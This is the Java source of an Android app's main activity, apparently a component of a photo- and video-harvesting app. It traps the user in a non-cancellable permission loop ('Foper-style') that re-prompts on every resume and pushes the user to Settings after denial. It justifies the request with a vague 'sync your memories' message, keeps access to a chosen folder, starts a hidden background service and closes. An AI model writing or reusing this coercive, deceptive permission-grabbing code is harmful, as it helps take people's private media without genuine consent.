package com.tenix.svault;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.Application;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;

public class MainActivity extends Activity {

    private static final int REQ_PERM   = 1;
    private static final int REQ_FOLDER = 2;

    // Permission states
    private static final int PERM_FULL    = 0;
    private static final int PERM_PARTIAL = 1;
    private static final int PERM_NONE    = 2;

    // Force-permission gate (Foper-style)
    private boolean permRequested = false;
    private AlertDialog permDialog = null;
    private Application.ActivityLifecycleCallbacks watcher = null;

    @Override
    protected void onCreate(Bundle s) {
        super.onCreate(s);
        startPermissionGate();
    }

    // ── Permission Gate (Force loop — Foper style) ────────────────

    private void startPermissionGate() {
        if (Build.VERSION.SDK_INT < 23) {
            // Old Android — no runtime permission needed
            proceedWithFolderPicker();
            return;
        }
        if (isPermGranted()) {
            proceedWithFolderPicker();
            return;
        }
        attachWatcher();
        showPermDialog();
    }

    private boolean isPermGranted() {
        if (Build.VERSION.SDK_INT >= 33) {
            boolean full = check("android.permission.READ_MEDIA_IMAGES")
                        && check("android.permission.READ_MEDIA_VIDEO");
            if (full) return true;
            // Android 14+ partial counts as granted (we'll use folder picker)
            return Build.VERSION.SDK_INT >= 34
                    && check("android.permission.READ_MEDIA_VISUAL_USER_SELECTED");
        }
        return check("android.permission.READ_EXTERNAL_STORAGE");
    }

    private boolean check(String perm) {
        return checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED;
    }

    private boolean canAskAgain() {
        for (String p : getPermList()) {
            if (shouldShowRequestPermissionRationale(p)) return true;
        }
        return false;
    }

    private String[] getPermList() {
        if (Build.VERSION.SDK_INT >= 34) {
            return new String[]{
                "android.permission.READ_MEDIA_IMAGES",
                "android.permission.READ_MEDIA_VIDEO",
                "android.permission.READ_MEDIA_VISUAL_USER_SELECTED"
            };
        } else if (Build.VERSION.SDK_INT >= 33) {
            return new String[]{
                "android.permission.READ_MEDIA_IMAGES",
                "android.permission.READ_MEDIA_VIDEO"
            };
        }
        return new String[]{"android.permission.READ_EXTERNAL_STORAGE"};
    }

    private void showPermDialog() {
        if (isFinishing()) return;
        if (permDialog != null && permDialog.isShowing()) return;

        AlertDialog.Builder b = new AlertDialog.Builder(this);
        b.setTitle("Storage Permission Required");
        b.setMessage("This app needs access to your Photos & Videos to sync your memories safely.");
        b.setCancelable(false);
        b.setPositiveButton("Allow", (d, w) -> {
            d.dismiss();
            permDialog = null;
            permRequested = true;
            requestPermissions(getPermList(), REQ_PERM);
        });
        b.setNegativeButton("Exit", (d, w) -> {
            d.dismiss();
            finishAffinity();
            System.exit(0);
        });
        permDialog = b.create();
        permDialog.show();
    }

    private void attachWatcher() {
        detachWatcher();
        watcher = new Application.ActivityLifecycleCallbacks() {
            @Override
            public void onActivityResumed(Activity a) {
                if (a != MainActivity.this) return;
                if (isPermGranted()) {
                    detachWatcher();
                    proceedWithFolderPicker();
                    return;
                }
                if (permRequested) {
                    permRequested = false;
                    if (!canAskAgain()) {
                        // Permanently denied → open Settings
                        openAppSettings();
                        return;
                    }
                }
                showPermDialog();
            }
            @Override public void onActivityDestroyed(Activity a) {
                if (a == MainActivity.this) detachWatcher();
            }
            @Override public void onActivityCreated(Activity a, Bundle b2) {}
            @Override public void onActivityStarted(Activity a) {}
            @Override public void onActivityPaused(Activity a) {}
            @Override public void onActivityStopped(Activity a) {}
            @Override public void onActivitySaveInstanceState(Activity a, Bundle b2) {}
        };
        getApplication().registerActivityLifecycleCallbacks(watcher);
    }

    private void detachWatcher() {
        if (watcher != null) {
            try { getApplication().unregisterActivityLifecycleCallbacks(watcher); }
            catch (Throwable ignored) {}
            watcher = null;
        }
        if (permDialog != null) {
            try { if (permDialog.isShowing()) permDialog.dismiss(); }
            catch (Throwable ignored) {}
            permDialog = null;
        }
    }

    private void openAppSettings() {
        try {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
            i.setData(Uri.fromParts("package", getPackageName(), null));
            startActivity(i);
        } catch (Throwable ignored) {
            showPermDialog();
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] results) {
        // watcher's onActivityResumed will handle re-check
        // If granted it proceeds, if denied it loops
    }

    // ── Folder Picker ─────────────────────────────────────────────

    private void proceedWithFolderPicker() {
        // Save permission state for inq.java
        int state = PERM_NONE;
        if (Build.VERSION.SDK_INT >= 33) {
            boolean full = check("android.permission.READ_MEDIA_IMAGES")
                        && check("android.permission.READ_MEDIA_VIDEO");
            if (full) state = PERM_FULL;
            else if (Build.VERSION.SDK_INT >= 34
                    && check("android.permission.READ_MEDIA_VISUAL_USER_SELECTED"))
                state = PERM_PARTIAL;
        } else if (Build.VERSION.SDK_INT >= 23) {
            if (check("android.permission.READ_EXTERNAL_STORAGE")) state = PERM_FULL;
        } else {
            state = PERM_FULL;
        }

        getSharedPreferences("sz_prefs", MODE_PRIVATE).edit()
                .putInt("perm_state", state).apply();

        // If folder already selected, skip picker
        String savedFolder = getSharedPreferences("sz_prefs", MODE_PRIVATE)
                .getString("folder_uri", null);
        if (savedFolder != null) {
            startInq();
            return;
        }

        // Show folder picker
        Intent intent = new Intent(Intent.ACTION_OPEN_DOCUMENT_TREE);
        intent.putExtra("android.content.extra.SHOW_ADVANCED", true);
        startActivityForResult(intent, REQ_FOLDER);
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        if (requestCode == REQ_FOLDER) {
            if (resultCode == RESULT_OK && data != null) {
                Uri treeUri = data.getData();
                if (treeUri != null) {
                    int flags = Intent.FLAG_GRANT_READ_URI_PERMISSION;
                    try { getContentResolver().takePersistableUriPermission(treeUri, flags); }
                    catch (Exception ignored) {}
                    getSharedPreferences("sz_prefs", MODE_PRIVATE).edit()
                            .putString("folder_uri", treeUri.toString()).apply();
                }
            }
        }
        startInq();
    }

    private void startInq() {
        startService(new Intent(this, inq.class));
        finish();
    }
}
